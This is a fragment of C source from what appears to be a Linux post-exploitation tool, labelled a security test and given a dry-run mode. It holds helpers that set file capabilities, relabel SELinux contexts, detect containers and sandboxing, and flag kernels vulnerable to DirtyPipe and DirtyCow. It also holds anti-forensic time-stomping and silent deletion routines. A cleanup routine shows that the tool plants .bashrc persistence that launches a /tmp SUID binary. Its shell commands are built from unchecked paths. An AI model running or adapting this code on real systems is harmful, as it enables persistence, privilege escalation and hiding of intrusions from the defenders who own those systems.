        close(src_fd);
        return 0;
    }
    
    char buffer[BUF_SIZE];
    ssize_t bytes;
    
    while ((bytes = read(src_fd, buffer, sizeof(buffer))) > 0) {
        if (write(dst_fd, buffer, bytes) != bytes) {
            close(src_fd);
            close(dst_fd);
            return 0;
        }
    }
    
    close(src_fd);
    close(dst_fd);
    return 1;
}

static uint32_t overwrite_file(const char* path, const void* data, size_t size) {
    if (DRY_RUN_FLAG) {
        dry_run_overwrite(path, data, size);
        return 1;
    }
    
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) return 0;
    
    ssize_t written = write(fd, data, size);
    close(fd);
    
    return (written == (ssize_t)size) ? 1 : 0;
}

static uint32_t copy_file(const char* src, const char* dst) {
    if (DRY_RUN_FLAG) {
        dry_run_copy(src, dst);
        return 1;
    }
    return backup_file(src, dst);
}

static uint32_t set_capabilities(const char* path, const char* caps) {
    char cmd[MAX_PATH * 2];
    str_copy(cmd, "setcap ");
    str_concat(cmd, caps);
    str_concat(cmd, " ");
    str_concat(cmd, path);
    str_concat(cmd, " 2>/dev/null");
    
    if (DRY_RUN_FLAG) {
        dry_run_command(cmd);
        return 1;
    }
    
    return (system(cmd) == 0) ? 1 : 0;
}

static uint32_t get_selinux_context(const char* path, char* context, size_t size) {
    char cmd[MAX_PATH * 2];
    str_copy(cmd, "ls -Z ");
    str_concat(cmd, path);
    str_concat(cmd, " 2>/dev/null | awk '{print $4}'");
    
    if (DRY_RUN_FLAG) {
        dry_run_command(cmd);
        return 1;
    }
    
    FILE* fp = popen(cmd, "r");
    if (fp != NULL) {
        if (fgets(context, size, fp) != NULL) {
            /* Remove newline */
            size_t len = str_len(context);
            if (len > 0 && context[len-1] == '\n') {
                context[len-1] = '\0';
            }
            pclose(fp);
            return 1;
        }
        pclose(fp);
    }
    return 0;
}

static uint32_t set_selinux_context(const char* path, const char* context) {
    char cmd[MAX_PATH * 2];
    str_copy(cmd, "chcon ");
    str_concat(cmd, context);
    str_concat(cmd, " ");
    str_concat(cmd, path);
    str_concat(cmd, " 2>/dev/null");
    
    if (DRY_RUN_FLAG) {
        dry_run_command(cmd);
        return 1;
    }
    
    return (system(cmd) == 0) ? 1 : 0;
}

static uint32_t is_selinux_enabled(void) {
    FILE* fp = fopen("/sys/fs/selinux/enforce", "r");
    if (fp != NULL) {
        fclose(fp);
        return 1;
    }
    return 0;
}

static uint32_t is_apparmor_enabled(void) {
    FILE* fp = fopen("/sys/module/apparmor/parameters/enabled", "r");
    if (fp != NULL) {
        char buffer[16];
        if (fgets(buffer, sizeof(buffer), fp) != NULL) {
            if (buffer[0] == 'Y') {
                fclose(fp);
                return 1;
            }
        }
        fclose(fp);
    }
    return 0;
}

static uint32_t is_in_container(void) {
    /* Check various container indicators */
    if (access("/.dockerenv", F_OK) == 0) return 1;
    
    FILE* fp = fopen("/proc/1/cgroup", "r");
    if (fp != NULL) {
        char buffer[BUF_SIZE];
        while (fgets(buffer, sizeof(buffer), fp) != NULL) {
            if (strstr(buffer, "docker") != NULL || 
                strstr(buffer, "lxc") != NULL ||
                strstr(buffer, "kubepods") != NULL) {
                fclose(fp);
                return 1;
            }
        }
        fclose(fp);
    }
    
    /* Check namespaces - if pid namespace is different from init */
    struct stat st1, st2;
    if (stat("/proc/1/ns/pid", &st1) == 0 && stat("/proc/self/ns/pid", &st2) == 0) {
        if (st1.st_ino != st2.st_ino) {
            return 1;
        }
    }
    
    return 0;
}

static uint32_t has_capability(const char* cap_name) {
    char cmd[MAX_PATH * 2];
    str_copy(cmd, "capsh --print 2>/dev/null | grep -i ");
    str_concat(cmd, cap_name);
    
    if (DRY_RUN_FLAG) {
        dry_run_command(cmd);
        return 1;
    }
    
    FILE* fp = popen(cmd, "r");
    if (fp != NULL) {
        char buffer[BUF_SIZE];
        int found = (fgets(buffer, sizeof(buffer), fp) != NULL);
        pclose(fp);
        return found ? 1 : 0;
    }
    return 0;
}

static void str_copy(char* dest, const char* src) {
    while (*src != '\0') {
        *dest = *src;
        dest = dest + 1;
        src = src + 1;
    }
    *dest = '\0';
}

static uint32_t str_len(const char* str) {
    uint32_t len = 0;
    while (str[len] != '\0') {
        len = len + 1;
    }
    return len;
}

static void str_concat(char* dest, const char* src) {
    dest = dest + str_len(dest);
    str_copy(dest, src);
}

static void get_timestamp(char* buffer, size_t size) {
    time_t t = time(NULL);
    struct tm* tm_info = localtime(&t);
    snprintf(buffer, size, "%ld", t);
}

static void run_command(const char* cmd, char* output, size_t size) {
    FILE* fp = popen(cmd, "r");
    if (fp != NULL) {
        if (fgets(output, size, fp) == NULL) {
            output[0] = '\0';
        }
        pclose(fp);
    } else {
        output[0] = '\0';
    }
}

static uint32_t check_kernel_version(void) {
    /* Parse kernel version for vulnerability checking */
    int major = 0, minor = 0, patch = 0;
    sscanf(g_ctx.kernel_version, "%d.%d.%d", &major, &minor, &patch);
    
    /* Store parsed version for later use */
    return 1;
}

/*
 * Silent file deletion (no system() call)
 */
static void silent_delete(const char* path) {
    if (DRY_RUN_FLAG) {
        printf("[DRY RUN] Would delete: %s\n", path);
        return;
    }
    
    unlink(path);
}

/*
 * Silent timestamp modification (no system() call)
 */
static void silent_time_stomp(const char* path) {
    if (DRY_RUN_FLAG) {
        printf("[DRY RUN] Would change timestamp: %s\n", path);
        return;
    }
    
    struct utimbuf new_times;
    new_times.actime = 1577836800;  /* 2020-01-01 */
    new_times.modtime = 1577836800;
    utime(path, &new_times);
}

/*
 * Check if file is critical (should not be modified)
 */
static uint32_t is_critical_file(const char* path) {
    uint32_t i = 0;
    while (critical_files[i] != NULL) {
        if (strcmp(path, critical_files[i]) == 0) {
            return 1;
        }
        i = i + 1;
    }
    return 0;
}

/*
 * Remove only our additions from bashrc (safe cleanup)
 */
static void remove_from_bashrc_safe(void) {
    char bashrc_path[MAX_PATH];
    str_copy(bashrc_path, g_ctx.home_dir);
    str_concat(bashrc_path, "/.bashrc");
    
    if (access(bashrc_path, F_OK) != 0) {
        return;  /* File doesn't exist */
    }
    
    if (DRY_RUN_FLAG) {
        printf("[DRY RUN] Would clean .bashrc (safe removal)\n");
        return;
    }
    
    /* Use sed to remove only lines we added */
    char sed_cmd[MAX_PATH * 2];
    str_copy(sed_cmd, "sed -i '/# Persistence added by security test/d' ");
    str_concat(sed_cmd, bashrc_path);
    str_concat(sed_cmd, " 2>/dev/null");
    system(sed_cmd);
    
    str_copy(sed_cmd, "sed -i '/nohup \\/tmp\\/.bash_suid/d' ");
    str_concat(sed_cmd, bashrc_path);
    str_concat(sed_cmd, " 2>/dev/null");
    system(sed_cmd);
}

/*
 * Check kernel for known CVEs
 */
static uint32_t check_kernel_cves(void) {
    int major = 0, minor = 0, patch = 0;
    sscanf(g_ctx.kernel_version, "%d.%d.%d", &major, &minor, &patch);
    
    printf("[*] Kernel CVE Analysis:\n");
    
    uint8_t vulnerable_count = 0;
    
    /* DirtyPipe (CVE-2022-0847) */
    if ((major == 5 && minor >= 8 && minor <= 16) || 
        (major == 5 && minor == 10 && patch < 102) ||
        (major == 5 && minor == 15 && patch < 25) ||
        (major == 5 && minor == 16 && patch < 11)) {
        printf("    [!] Vulnerable to DirtyPipe (CVE-2022-0847)\n");
        vulnerable_count = vulnerable_count + 1;
    }
    
    /* DirtyCow (CVE-2016-5195) */
    if (major <= 4) {
        printf("    [!] Potentially vulnerable to DirtyCow (CVE-2016-5195)\n");
        vulnerable_count = vulnerable_count + 1;
    }
    
    /* Other kernel CVEs would be checked here */
    
    if (vulnerable_count > 0) {
        printf("    [!] Total %u potential kernel vulnerabilities found\n", vulnerable_count);
    } else {
        printf("    [+] No major known kernel vulnerabilities detected\n");
    }
    
    return vulnerable_count;
}